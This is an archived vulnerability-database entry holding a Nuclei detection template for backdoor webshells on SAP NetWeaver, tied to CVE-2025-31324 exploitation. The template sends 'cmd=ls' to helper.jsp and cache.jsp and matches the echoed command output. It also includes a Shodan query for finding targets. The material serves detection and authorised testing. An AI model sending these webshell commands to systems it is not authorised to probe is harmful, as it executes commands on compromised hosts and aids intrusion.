---
title: 'sap-netweaver-backdoor: SAP NetWeaver - Backdoor Detection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SAP NetWeaver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/jOeexYh3YrBG-STtrPGDNaohq-cqUgZBx8iFlFoIQocozCPc3ozQNSgMoxVclrvQ8RXJ41fQEqoWDks86J13nDDhs_7Teei8HQ
references:
- https://cloud.projectdiscovery.io/library/sap-netweaver-backdoor
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sap-netweaver-backdoor_27054
- https://redcanary.com/blog/threat-intelligence/cve-2025-31324/
- https://thehackernews.com/2025/07/hackers-exploit-sap-vulnerability-to.html
- https://onapsis.com/blog/how-to-remediate-sap-zero-day-cve-2025-31324/
- https://www.darktrace.com/blog/auto-color-backdoor-how-darktrace-thwarted-a-stealthy-linux-intrusion
- https://reliaquest.com/blog/threat-spotlight-reliaquest-uncovers-vulnerability-behind-sap-netweaver-compromise/
- https://www.cyber.gc.ca/en/alerts-advisories/vulnerabilities-impacting-sap-netweaver-cve-2025-31324-cve-2025-42999
- https://www.rapid7.com/blog/post/2025/04/28/etr-active-exploitation-of-sap-netweaver-visual-composer-cve-2025-31324/
- https://www.forescout.com/blog/threat-analysis-sap-vulnerability-exploited-in-the-wild-by-chinese-threat-actor/
---

# sap-netweaver-backdoor: SAP NetWeaver - Backdoor Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jOeexYh3YrBG-STtrPGDNaohq-cqUgZBx8iFlFoIQocozCPc3ozQNSgMoxVclrvQ8RXJ41fQEqoWDks86J13nDDhs_7Teei8HQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SAP NetWeaver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detected a potential backdoor in SAP NetWeaver allowing unauthorized command execution.

## PoC

```yaml
id: sap-netweaver-backdoor

info:
  name: SAP NetWeaver - Backdoor Detection
  author: DhiyaneshDk
  severity: critical
  description: |
    Detected a potential backdoor in SAP NetWeaver allowing unauthorized command execution.
  reference:
    - https://www.bleepingcomputer.com/news/security/sap-fixes-suspected-netweaver-zero-day-exploited-in-attacks/
  metadata:
    max-request: 1
    shodan-query: html:"SAP NetWeaver Application Server Java"
    verified: true
  tags: sap,netweaver,backdoor,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/irj/helper.jsp?cmd=ls"
      - "{{BaseURL}}/irj/cache.jsp?cmd=ls"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Command: ls<BR>"
          - "sap"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022051ecdfd8e12d4590b66d63f47eaa1966fe16d305cddd3dca23c076903f24f7b4022100a5a0a6668aa767ce0511e9bd6e0daf3239431a8c9f2b21657fd0882e5f6ef914:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sap-netweaver-backdoor-sap-netweaver-backdoor-detection.yaml`](../../pocs/2025/2025_sap-netweaver-backdoor-sap-netweaver-backdoor-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml
- https://cloud.projectdiscovery.io/library/sap-netweaver-backdoor
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sap-netweaver-backdoor_27054
- https://redcanary.com/blog/threat-intelligence/cve-2025-31324/
- https://thehackernews.com/2025/07/hackers-exploit-sap-vulnerability-to.html
- https://onapsis.com/blog/how-to-remediate-sap-zero-day-cve-2025-31324/
- https://www.darktrace.com/blog/auto-color-backdoor-how-darktrace-thwarted-a-stealthy-linux-intrusion
- https://reliaquest.com/blog/threat-spotlight-reliaquest-uncovers-vulnerability-behind-sap-netweaver-compromise/
- https://www.cyber.gc.ca/en/alerts-advisories/vulnerabilities-impacting-sap-netweaver-cve-2025-31324-cve-2025-42999
- https://www.rapid7.com/blog/post/2025/04/28/etr-active-exploitation-of-sap-netweaver-visual-composer-cve-2025-31324/
- https://www.forescout.com/blog/threat-analysis-sap-vulnerability-exploited-in-the-wild-by-chinese-threat-actor/
